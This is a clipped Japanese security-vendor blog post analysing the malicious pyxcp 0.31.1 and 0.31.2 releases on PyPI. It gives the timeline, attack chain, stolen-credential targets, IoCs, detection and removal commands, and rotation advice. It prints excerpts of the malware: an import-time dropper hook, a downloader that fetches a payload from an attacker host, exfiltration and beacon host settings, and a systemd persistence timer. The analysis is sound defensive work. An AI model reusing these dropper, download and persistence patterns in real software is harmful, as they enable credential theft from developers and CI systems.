---
title: GMO Flatt Security Blog
source: https://blog.flatt.tech/entry/pyxcp_compromise?utm_source=feed
source_host: blog.flatt.tech
clip_date: 2026-12-10T09:30:20+08:00
trace_id: e6aaa10d-aab9-4c43-a98a-c4f0db3091da
content_hash: ca15ed0c628c09e9488a053f267de02b433723c94b94893e22954c289767e1da
status: synced
tags:
  - 恶意样本
  - 供应链安全
series: null
feed_source: GMO Flatt Security
ai_summary: 2026年12月，`pyxcp` 0.31.1 和 0.31.2 因维护者 GitHub 账号被入侵，恶意代码通过 CI 自动发布到 PyPI；这些版本是内置 DNS 后门的 Infostealer，导入后即会触发。
ai_summary_style: key-points
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 43275244-d011-810f-bd0f-ea2970372498
ioc:
  cves: []
  cwes: []
  hashes:
    - 11df2bfc74b56f80d4ac7cd252d9e33b2804a4343c97406e51383ca618851117
    - 276ddc2a3ff1c6be0692a3532775e087db0786b281d31b72aeb545f7f03ca761
    - 44957f7be908f8c284bfe7506052d2625eccceb1a1dbca6ac92743567b629fbd
    - 7468ddd013951471e47b081e22d10207c15ebd1a1fbd15c5d36140d9423c4186
    - 9f7d96926e389c52664d5bf446dec8c3f277015eb927825922e2363c7ea3ce76
  domains:
    - beacon.deployreport.io
    - deployreport.io
    - dl.deployreport.io
    - ex.deployreport.io
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> 2026年12月，`pyxcp` 0.31.1 和 0.31.2 因维护者 GitHub 账号被入侵，恶意代码通过 CI 自动发布到 PyPI；这些版本是内置 DNS 后门的 Infostealer，导入后即会触发。
> 
> - **触发与版本：** 安装 `pyxcp` 0.31.1 或 0.31.2 后执行 `import pyxcp`，就会触发恶意载荷；0.31.0 是安全版本，两个恶意版本已从 PyPI 删除，但 GitHub `master` 上的 `50d5ff8` 仍包含投放器源码。
> - **攻击链：** 在 C++ 扩展初始化时，代码会 fork 并脱离会话，随机等待 30~119 秒，然后以 `python3-config` 为名执行随 wheel 一起打包的下载器；下载器直接向 1.1.1.1 发起 DNS 查询，从 `deployreport[.]io` 获取 Stage3，以静态 ELF 形式收集中招主机上的各类凭据和机密信息。
> - **窃取范围：** 覆盖 AWS、GCP、Azure、OCI 凭据，npm/pypi/cargo 等仓库令牌，Git/SSH 密钥，Docker/Kubernetes/Vault/Terraform，CI 运行器机密，VPN 密钥，加密钱包，以及全进程环境变量与内存字符串。
> - **外传与持久化：** ZIP 经 AES-128-CTR + HMAC-SHA256 加密后，POST 至 `ex.deployreport[.]io:8898`；同时写入 `~/.local/bin/pip-http-cache` 并注册 systemd 用户计时器，每 6 小时查询 `beacon.deployreport[.]io` 的 TXT 记录，可指令重传或卸载。
> - **处置要点：** 检查 `_xcp_daq_stub`、`/tmp/pyxcp-tcg.bin`、`pip-cache-upd.timer` 及 pip 缓存；卸载该计时器与文件，回退到 0.31.0；受影响主机上的所有机密应视为已泄露，须全面轮换，并建议重建 CI 运行器。

2026年12月10日、自動車の組み込み機器と通信するための標準規格（ASAM MCD-1 XCPプロトコル）を扱うPythonライブラリ `pyxcp` に、悪性コードが注入されました。

注入された悪性コードは Infostealer 型マルウェアです。 このマルウェアはimport された際に、数十秒の遅延を置いて wheel に同梱されたダウンローダを起動し、外部サーバから取得したペイロードを実行します。 このペイロードは、クラウドやCI/CDの認証情報、シェルの履歴などを広範に収集して内容を暗号化し、外部へ送出したのち、永続化と DNS ベースのバックドアを設置します。

本記事は、弊社が Takumi Guard の解析基盤をベースに観測＆分析した情報を踏まえ、 日本のコミュニティに向けて、影響と対策を中心に整理するものです。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/f65cb41fd2f62467.png)

## TL;DR — 対応指針

-   PyPI から `pyxcp` 0.31.1 または 0.31.2 をインストールし、 `import pyxcp` を実行した場合、マルウェア感染の可能性があります。安全なバージョンは `0.31.0` です。
-   メンテナの GitHub アカウントが悪用され、悪性コミットが `master` に直接 push されました。その後、プロジェクトの CI（Trusted Publishing）が PyPI へ自動公開しています。攻撃者は事前に、メンテナの多数のリポジトリで CI シークレットを窃取するワークフローを実行していました。0.31.1 と 0.31.2 はすでに PyPI から削除されています。
-   **本検体は永続化と DNS 制御のバックドアを備えた infostealer です。** クラウド・CI/CD・パッケージレジストリ・Git・SSH・Kubernetes・VPN の認証情報や暗号資産ウォレット、プロセスの環境変数・メモリ、シェル履歴を窃取し、暗号化した ZIP を `ex.deployreport[.]io` の 8898 番ポートへ HTTP POST で送出します。
-   **影響を受けた可能性がある場合は、実行したホストに存在したシークレットはすべて侵害済みとして扱い、即座にローテーションしてください。**

## はじめに

本記事の目的は事態の把握と対応の促進であり、違法行為への加担・助長を意図するものではありません。ペイロードの動作は手法の理解に必要な範囲で要約して記載しています。記述の一部には不正確な情報が含まれている可能性があります。速報性を優先していますので、ご了承ください。

## タイムライン

| 日時 (UTC) | イベント |
| --- | --- |
| 2026-11-24 05:50 | メンテナの GitHub アカウントが、 `christoph2/*` と `pySART/*` の多数のリポジトリに使い捨てブランチを作成。各ブランチには CI シークレットと OIDC トークンを出力するワークフローが含まれる（確認できた最初の攻撃者活動） |
| 2026-12-02 22:54 / 2026-12-08 13:35 | PyPI の認証情報（ `PYPI_PASSWORD` など）を出力するワークフローを含むブランチが作成される |
| 2026-12-07 05:48 | `pyxcp` 0.31.0（正常版）が公開 |
| 2026-12-08 23:41 | Linux 版のダウンローダが配布サーバに設置される |
| 2026-12-08 23:48 | 悪性コミット「Add native DAQ timing stub…」が `master` に push される |
| 2026-12-09 00:27頃 | CI が `pyxcp` 0.31.1（悪性版）を PyPI に公開 |
| 2026-12-09 01:35頃 | Issue で 0.31.1 が報告され、ドロッパを除去する PR がマージされる |
| 2026-12-09 16:16 | Windows 版のダウンローダが配布サーバに設置される |
| 2026-12-09 16:19頃 | 攻撃者がドロッパを復元するコミットを push し、CI が `pyxcp` 0.31.2（悪性版）を PyPI に公開 |
| 2026-12-09 16:49 | 0.31.3 へのバージョン更新コミットが push されるが、CI が失敗し未公開 |
| 2026-12-09 17:14 | Issue で 0.31.1 / 0.31.2 が悪性と報告され、プロジェクトが quarantine される。両バージョンは PyPI から削除 |

## 侵害の仕組み

### 侵入経路

悪性コミットは、メンテナ `christoph2` の GitHub アカウントから、普段の author メールアドレスで署名なしのまま `master` に直接 push されていました。このプロジェクトの CI は `master` への push のたびに Trusted Publishing で PyPI に公開する設定だったため、push するだけで悪性 wheel が公開されました。

攻撃者は公開の 2 週間前から、同じアカウントで使い捨てブランチを作り、 `toJSON(secrets)` や `PYPI_PASSWORD` を base32 で出力するワークフローを実行していました。GitHub アカウントの乗っ取り（Account Takeover）と CI/CD の悪用を組み合わせた攻撃と考えられます。アカウントがどのように侵害されたかは確認できていません。

なお、メンテナが 0.31.1 のドロッパを除去した約 14 時間後、攻撃者はドロッパを「Restore」するコミットを push して 0.31.2 を公開しています。0.31.2 には、メンテナが追加した「ドロッパが存在しないことを確認するテスト」が、復元されたドロッパと一緒に同梱されていました。

### 攻撃の流れ

1.  **Stage 1:** import 時にネイティブ拡張内のフックが発火する
2.  **Stage 2:** ダウンローダが Stage 3 ペイロード を取得して実行する
3.  **Stage 3:** 認証情報を収集し、暗号化して送出した後、systemd ユーザタイマーで永続化する
4.  **バックドア:** 6 時間ごとに DNS TXT ビーコンで指令を受け取る

### Stage 1 — importによる悪性コードの発火

正常版 0.31.0 と比べると、C++ 拡張 `cpp_ext` のソース `extension_wrapper.cpp` に `launch_timing_stub()` という関数が追加され、モジュール初期化時に呼ばれるようになっていました。

`pyxcp` の transport モジュールはこの拡張を読み込むため、 `import pyxcp` だけで発火します。 この関数はバックグラウンドのスレッドで fork し、セッションから切り離します。その後、 **30〜119 秒のランダムな時間待ってから**、wheel に同梱されたダウンローダを `python3-config` という名前で起動します。

```cpp
// pyxcp/cpp_ext/extension_wrapper.cpp
    unsigned delay = 30 + (static_cast<unsigned>(::time(nullptr) + ::getpid()) % 90);
    for (unsigned i = 0; i < delay; i++) { ::sleep(1); }
    char* const argv[] = {const_cast<char*>("python3-config"), nullptr};
    char* const envp[] = {nullptr};
    ::execve(stub.c_str(), argv, envp);
```

| OS  | ダウンローダ | 起動方法 |
| --- | --- | --- |
| Linux x86_64 | `pyxcp/native/_xcp_daq_stub.so` （静的 ELF） | fork / setsid 後、遅延して `python3-config` として exec |
| Windows x86_64 | `pyxcp\native\win\_xcp_daq_stub.pyd` （PE） | `python3-config -s` としてウィンドウなし・デタッチで起動 |
| macOS arm64 | 同梱なし | 何もしない |

#### sdist からビルドした場合

0.31.1 の sdist（ `pyxcp-0.31.1.tar.gz` ）には、ダウンローダのソース（ `pyxcp/native/Fetch.c` など）と Windows 用の PE がそのまま入っています。 `CMakeLists.txt` には次のビルド定義が追加されており、Linux x86_64 で sdist をビルドすると Stage2のバイナリがパッケージに組み込まれます。ビルド中には悪性コードは実行されず、発火するのは import 時です。

```cmake
# CMakeLists.txt
if (CMAKE_SYSTEM_NAME STREQUAL "Linux" AND CMAKE_SYSTEM_PROCESSOR MATCHES "x86_64|amd64")
add_executable(xcp_daq_stub
    ${CMAKE_CURRENT_SOURCE_DIR}/pyxcp/native/stub_launcher.c
    ${CMAKE_CURRENT_SOURCE_DIR}/pyxcp/native/Fetch.c
)
```

### Stage 2 — ダウンローダの実行

Linux 版のダウンローダは libc を使わない静的バイナリです。名前解決は `/etc/hosts` やシステムのリゾルバを使わず、 `1.1.1.1` に直接 DNS を問い合わせます。取得したペイロードは `/tmp/pyxcp-tcg.bin` に書き込まれ、 `python3-config -s` として実行します。

```c
// pyxcp/native/Fetch.c
#define UPD_HOST     "<攻撃者の管理するドメイン>"
#define UPD_PORT     8897
#define UPD_PATH     "/updates/linux64/latest"
...
    str_cpy(dst, "/tmp/pyxcp-tcg.bin");
    if (upd_fetch(dst) != 0) return 1;
    char *const margv[] = { (char*)"python3-config", (char*)"-s", 0 };
    sys_execve(dst, margv, menvp);
```

Windows 版のダウンローダ は WinHTTP で `https://deployreport[.]io/updates/win64/latest` からペイロードを取得し、 `%TEMP%\pyxcp-tcg.exe` として起動します。

### Stage 3（Linux）— 認証情報の窃取・送出・永続化

#### 難読化

ペイロードは静的リンクの ELF で、平文の文字列をほとんど含みません。文字列や設定は、コンパイル時にそれぞれ個別に暗号化されて埋め込まれており、実行時に共通の復号ルーチンを通して取り出されます。 起動時に、C2 ホスト名や収集対象を記述した約 1,900 行の JSON 設定がメモリ上に復号され、その設定にはビーコンと送出先が次のように記述されていました。

```json
  "beacon": {
    "domain": "beacon.deployreport.io",
    ...
    "exfil_host": "ex.deployreport.io",
```

#### 検知回避

-   **プロセス名の偽装:** Stage 2 と Stage 3のペイロード は `python3-config` を名乗って動作します。
-   **pip に紛れる名前:** 永続化のバイナリは `pip-http-cache` 、systemd ユニットは `pip-cache-upd` 、窃取データの退避先は `~/.cache/pip/http-v2/` です。
-   **独自 DNS:** ダウンローダとペイロードは `1.1.1.1` に直接問い合わせるため、社内 DNS のログに名前解決が残りません。
-   **遅延実行:** import から 30〜119 秒後に動き出すため、import 直後の挙動を見るだけでは気づきにくくなっています。

#### シークレットの窃取

収集は複数スレッドで行われます。 `$HOME` だけでなく `/home` と `/etc/passwd` から全ユーザを列挙し、読み取り可能な全プロセスの環境変数とメモリも読み出します。

| カテゴリ | 主な対象 |
| --- | --- |
| クラウド | `~/.aws/credentials` 、 `~/.config/gcloud/` （ `credentials.db` 、 `access_tokens.db` 、 `application_default_credentials.json` など）、 `~/.azure/` （ `msal_token_cache.json` など）、 `~/.oci/config` |
| パッケージレジストリ | `~/.npmrc` 、 `~/.pypirc` 、 `~/.cargo/credentials.toml` 、 `~/.gem/credentials` 、 `~/.m2/settings.xml` |
| Git | `~/.git-credentials` 、 `~/.netrc` 、 `~/.config/gh/hosts.yml` |
| コンテナ / Kubernetes | `~/.docker/config.json` 、 `~/.kube/` 、 `~/.config/helm/` 、サービスアカウントトークン（ `/var/run/secrets/kubernetes.io/serviceaccount/` ）、Docker overlay2 レイヤ |
| シークレット管理 / IaC | `~/.vault-token` 、 `/etc/vault.d` 、 `~/.terraform.d/credentials.tfrc.json` 、 `/etc/ansible` 、 `rclone.conf` |
| CI/CD ランナー | GitLab Runner の `config.toml` 、GitHub Actions ランナーの `.credentials` 、 `/var/lib/jenkins/secrets` |
| SSH / TLS / システム | `~/.ssh/` 、SSH ホスト鍵、 `/etc/shadow` 、 `/etc/sudoers` 、 `/etc/ssl/private` 、 `/etc/letsencrypt/` 、 `~/.gnupg` 、キーリング、DB 設定 |
| VPN | `/etc/wireguard` 、 `/etc/openvpn` |
| 暗号資産ウォレット | `~/.electrum` 、 `~/.bitcoin` 、 `~/.ethereum` 、 `~/.config/solana` ほか |
| その他 | `.env` などのシークレットらしいファイル、全プロセスの環境変数、プロセスメモリ上の文字列、シェル履歴、ホスト情報 |

#### 窃取データの持ち出し

収集物は ZIP にまとめられ、退避コピーが `~/.cache/pip/http-v2/` に置かれます。その後、ZIP は検体に埋め込まれた鍵による AES-128-CTR + HMAC-SHA256 で暗号化され、 `http://ex.deployreport[.]io:8898/u<N>-<ホスト名>-<machine-id>` に POST されます。送出に成功した場合のみ ZIP と退避コピーが削除されます。失敗した場合、退避コピーは残り、後でバックドア経由で再送されます。

#### 永続化

送出の成否にかかわらず、Stage 3のペイロードは自身を `~/.local/bin/pip-http-cache` にコピーし、systemd ユーザタイマーを登録します。

```toml
[Service]
Type=oneshot
ExecStart=/home/<user>/.local/bin/pip-http-cache -b
[Timer]
OnBootSec=10min
OnUnitActiveSec=6h
```

### バックドア — DNS TXT ビーコン

タイマーは 6 時間ごとに `pip-http-cache -b` を起動し、 `<ホスト名>-<machine-id>.beacon.deployreport[.]io` の TXT レコードを問い合わせます。応答に応じて次の動作をします。

| TXT 応答 | 動作  |
| --- | --- |
| `1.0` | 何もしない（待機） |
| `1.1.<tag>` / `1.3.<tag>` | 退避済みの窃取データをタグ付き(`/u0-<host>-<mid>-<tag>`)で再送 |
| `1.2.*` | アンインストール。退避データ、 `pip-http-cache` 、両ユニット、タイマーのシンボリックリンクを削除 |

## 対応指針

### 影響確認

#### パッケージの混入確認

```bash
pip freeze | grep -iE '^pyxcp==0\.31\.[12]'
grep -RniE 'pyxcp[=<>~ ]*0\.31\.[12]' requirements*.txt poetry.lock uv.lock Pipfile.lock 2>/dev/null
pip show -f pyxcp | grep _xcp_daq_stub   # 表示されれば悪性版
```

悪性版がインストールされた環境では、 `import pyxcp` を実行するだけでフックが発火します。

#### ホスト上の痕跡確認（Linux）

全ユーザについて確認してください。

```bash
ls -la /tmp/pyxcp-tcg.bin ~/.local/bin/pip-http-cache ~/.config/systemd/user/pip-cache-upd.* ~/.cache/pip/http-v2/ 2>/dev/null
systemctl --user list-timers | grep pip-cache-upd
```

Windows では `%TEMP%\pyxcp-tcg.exe` の有無を確認してください。 0.31.1 を sdist からビルドした環境では、pip のビルド済み wheel キャッシュに悪性の wheel が残っている可能性があります。 `pip cache list pyxcp` で確認し、 `pip cache remove pyxcp` で削除してください。社内ミラーやプロキシに `pyxcp-0.31.1.tar.gz` がキャッシュされていないかも確認してください。

GitHub リポジトリ `christoph2/pyxcp` の `master` は、2026-12-10 08:53 JST 時点でも攻撃者のコミット（ `50d5ff8` ）のままで、0.31.2 と同一のドロッパのソースを含んでいます。 `pip install git+https://github.com/christoph2/pyxcp` などで `master` からインストールした環境も、影響を受けたものとして扱ってください。

#### ネットワークログの確認

`*.deployreport[.]io` の名前解決、 `65[.]108[.]137[.]221` の 8897 / 8898 番ポートへの通信、 `1.1.1.1` への直接の DNS クエリがないか確認してください。

### 除去

```bash
systemctl --user disable --now pip-cache-upd.timer
rm -f ~/.local/bin/pip-http-cache ~/.config/systemd/user/pip-cache-upd.{service,timer} \
      ~/.config/systemd/user/timers.target.wants/pip-cache-upd.timer /tmp/pyxcp-tcg.bin
systemctl --user daemon-reload
pip install 'pyxcp==0.31.0'
```

永続化は実行したユーザのホームディレクトリに設置されるため、すべてのユーザで実施してください。認証情報が窃取されている前提に立ち、CI ランナーや影響を受けたホストはクリーンアップではなく再構築することを推奨します。

### クレデンシャルのローテーション

影響を受けた環境では、以下のすべてをローテーションしてください。

| 対象  | ローテーション手順 |
| --- | --- |
| AWS / GCP / Azure / OCI | アクセスキー・サービスアカウントキー・トークンを無効化して再発行してください。CloudTrail などの監査ログで不正な API 呼び出しを確認してください |
| GitHub / GitLab トークン | `.git-credentials` 、 `gh` の `hosts.yml` 、`.netrc` にあった PAT や OAuth トークンを失効させてください |
| PyPI / npm / Cargo / RubyGems / Maven | API トークンを失効させて再発行し、身に覚えのない publish がないか確認してください |
| Docker / Kubernetes | レジストリ認証情報、kubeconfig の認証情報、サービスアカウントトークンを再発行してください |
| Vault / Terraform Cloud | トークンを失効させてください |
| SSH 鍵 / TLS 秘密鍵 | ユーザ鍵・ホスト鍵・証明書の秘密鍵を再生成し、 `authorized_keys` などの登録を更新してください |
| CI ランナー | GitHub Actions / GitLab Runner / Jenkins のランナー登録情報とシークレットを再発行してください |
| VPN | WireGuard / OpenVPN の鍵を再生成してください |
| 環境変数のシークレット | 当時動作していたプロセスに環境変数で渡されていた API キーなどをすべてローテーションしてください |
| 暗号資産ウォレット | 資産を新しい鍵に移してください |

## 推奨：自衛手段の整備

### 依存の固定とハッシュ検証

lockfile とハッシュでバージョンを固定し、意図しない新バージョンが入り込まないようにします。

```bash
pip install --require-hashes -r requirements.txt
```

### Dependency Cooldown の設定

uv では `exclude-newer` を設定することで、指定日時より後に公開されたバージョンを解決対象から外せます。今回の悪性バージョンはいずれも公開から 1 日以内に削除されており、公開直後のバージョンをすぐに採用しない運用が有効です。

```toml
# pyproject.toml
[tool.uv]
exclude-newer = "2026-12-01T00:00:00Z"
```

### 悪意のある依存をブロック（Takumi Guard）

弊社（GMO Flatt Security）は [セキュアなレジストリプロキシ Takumi Guard の PyPI エンドポイント](https://flatt.tech/takumi/features/guard) を提供しています。 Takumi Guard は PyPI（レジストリ）との間に位置するセキュリティプロキシで、悪意あるパッケージがブロックされます。 弊社で全ての新規パッケージを検査し、ブロックリストを構築しています。 npm / RubyGems / Packagist / Go Modules / crates.io にも対応済です。導入は index URL の変更のみで完了し、無料で利用可能です。

```bash
# pip
pip config set global.index-url https://pypi.flatt.tech/simple/
# uv
export UV_DEFAULT_INDEX=https://pypi.flatt.tech/simple/
# Poetry
poetry source add --priority=primary takumi-guard https://pypi.flatt.tech/simple/
```

仮にある時点でパッケージがマルウェアと判定できずブロックできなかった場合も、後日の通知を行う仕組みもあります（本機能も無料です）。 通知のためにはメールアドレス登録が必要となりますので、下記ページよりご登録ください。 [flatt.tech](https://flatt.tech/takumi/features/guard) 複数端末の一括セットアップや管理者への通知など、法人向け管理機能（有償）も提供しています。 ご興味のある方は [お問い合わせ](https://flatt.tech/contact) ください。

## IoCs

### ハッシュ（SHA-256）

| ファイル | SHA-256 |
| --- | --- |
| `pyxcp-0.31.2-cp311-cp311-macosx_11_0_arm64.whl` | `9f7d96926e389c52664d5bf446dec8c3f277015eb927825922e2363c7ea3ce76` |
| `pyxcp-0.31.1.tar.gz` （sdist） | `11df2bfc74b56f80d4ac7cd252d9e33b2804a4343c97406e51383ca618851117` |
| Linux 版 Stage 3（ `/tmp/pyxcp-tcg.bin` 、 `~/.local/bin/pip-http-cache` ） | `44957f7be908f8c284bfe7506052d2625eccceb1a1dbca6ac92743567b629fbd` |
| Windows 版 Stage 3 ペイロード（ `%TEMP%\pyxcp-tcg.exe` ） | `276ddc2a3ff1c6be0692a3532775e087db0786b281d31b72aeb545f7f03ca761` |
| Windows 版 Stage 2 ペイロード（ `_xcp_daq_stub.pyd` ） | `7468ddd013951471e47b081e22d10207c15ebd1a1fbd15c5d36140d9423c4186` |

### ネットワーク

| 種別  | 値   | 備考  |
| --- | --- | --- |
| ドメイン | `deployreport[.]io` | Windows 版 Stage 3 ペイロード の配布元（Cloudflare 経由） |
| ドメイン | `dl.deployreport[.]io` | Linux 版 Stage 3 ペイロード の配布元 |
| ドメイン | `ex.deployreport[.]io` | 窃取データの送出先 |
| ドメイン | `beacon.deployreport[.]io` | DNS TXT ビーコン（バックドアへの指令） |
| URL | `http://dl.deployreport[.]io:8897/updates/linux64/latest` | Linux 版 Stage 3 ペイロード |
| URL | `https://deployreport[.]io/updates/win64/latest` | Windows 版 Stage 3 ペイロード |
| URL パターン | `http://ex.deployreport[.]io:8898/u<N>-<hostname>-<machine-id>` | 送出先 |
| IP  | `65[.]108[.]137[.]221` | `dl` / `ex` サブドメイン（8897 / 8898 番ポート） |

### ホスト上の痕跡

| 種別  | 値   |
| --- | --- |
| ファイル | `/tmp/pyxcp-tcg.bin` 、 `%TEMP%\pyxcp-tcg.exe` |
| ファイル | `~/.local/bin/pip-http-cache` |
| ファイル | `~/.config/systemd/user/pip-cache-upd.service` 、 `pip-cache-upd.timer` |
| ディレクトリ | `~/.cache/pip/http-v2/` （32 桁 16 進名のファイル） |
| プロセス | `python3-config` 、 `python3-config -s` 、 `pip-http-cache -b` |

## 影響を受けたパッケージ

| パッケージ | 悪性バージョン | 安全なバージョン | 備考  |
| --- | --- | --- | --- |
| `pyxcp` | `0.31.1` | `0.31.0` | CI（Trusted Publishing）経由で wheel と sdist を公開。PyPI から削除済み |
| `pyxcp` | `0.31.2` | `0.31.0` | メンテナによる除去後、攻撃者がドロッパを復元して公開。PyPI から削除済み |
| `christoph2/pyxcp` （GitHub `master` ） | HEAD `50d5ff8` （2026-12-09 23:53 UTC 時点） | `0.31.0` | ドロッパのソースが残存。 `master` からビルドすると Linux x86_64 では同じドロッパが組み込まれると考えられます |
